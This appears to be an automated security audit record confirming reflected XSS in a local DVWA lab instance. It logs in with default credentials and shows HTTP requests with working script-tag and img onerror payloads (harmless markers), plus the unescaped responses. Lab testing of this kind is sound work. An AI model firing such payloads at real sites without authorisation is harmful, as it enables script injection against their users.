# H3 Independent Audit — Reflected XSS at `/vulnerabilities/xss_r/`

**Hypothesis:** The `name` GET parameter at `vulnerabilities/xss_r/` is echoed into the page without encoding, enabling reflected XSS.  
**Class:** xss-reflected  
**Auditor method:** independent-subagent (raw HTTP; no verifier evidence consulted)  
**Target:** `http://localhost:4280` (DVWA, security=low, session as admin)

## Setup (independent)

1. Obtained CSRF token from `GET /login.php`.
2. Authenticated: `POST /login.php` with `username=admin`, `password=password`, valid `user_token` → `302` to `index.php`.
3. Confirmed cookie `security=low` and session access to `/vulnerabilities/xss_r/` (page title "Vulnerability: Reflected Cross Site Scripting (XSS)", form field `name`).

## Success criterion (auditor-defined)

A unique marker payload supplied via `name` must appear in the HTML response body **as raw markup** (not HTML-entity-encoded). For a `<script>` payload, the literal string `<script>...marker...</script>` must be present inside the document so a browser would parse it as a script element. Secondary criterion: same for an event-handler payload (`onerror=`).

## Test 1 — script tag reflection

**Request (auditor payload, unique marker `AUDIT_H3_9f3a2c`):**

```http
GET /vulnerabilities/xss_r/?name=%3Cscript%3Ewindow.__AUDIT_H3_9f3a2c%3D1%3C/script%3E HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

Decoded `name` value: `<script>window.__AUDIT_H3_9f3a2c=1</script>`

**Observed (HTTP 200, `Content-Type: text/html;charset=utf-8`, `X-XSS-Protection: 0`):**

Relevant body fragment:

```html
<pre>Hello <script>window.__AUDIT_H3_9f3a2c=1</script></pre>
```

**Checks:**

| Check | Result |
|--------|--------|
| Marker `AUDIT_H3_9f3a2c` present in body | Yes |
| Unescaped `<script>window.__AUDIT_H3_9f3a2c=1</script>` present | Yes |
| Entity-encoded form (`&lt;script...`) for this payload | No |

## Test 2 — event-handler reflection (second vector)

**Request:**

```http
GET /vulnerabilities/xss_r/?name=<url-encoded <img src=x onerror=window.__AUDIT_H3_img=1>> HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

**Observed fragment:**

```html
<pre>Hello <img src=x onerror=window.__AUDIT_H3_img=1></pre>
```

Unescaped `onerror=` handler present in HTML → browser would execute on image load failure.

## Verdict

**audited-confirmed.** Independently reproduced reflected XSS: the `name` GET parameter is concatenated into a `Hello …` response inside `<pre>` with no output encoding at security level low. Both a classic `<script>` payload and an `<img onerror=…>` payload reflect as live HTML/JS, not as text.

## Notes

- Did not open or reuse verifier evidence (`H3.md` or any prior payload).
- Raw HTTP is sufficient for this class: reflection of unescaped executable markup into `text/html` is observable without a browser; client-side execution would follow from HTML parsing.
- Confirmed security context in page footer: Username admin, Security Level low, PHPIDS disabled.
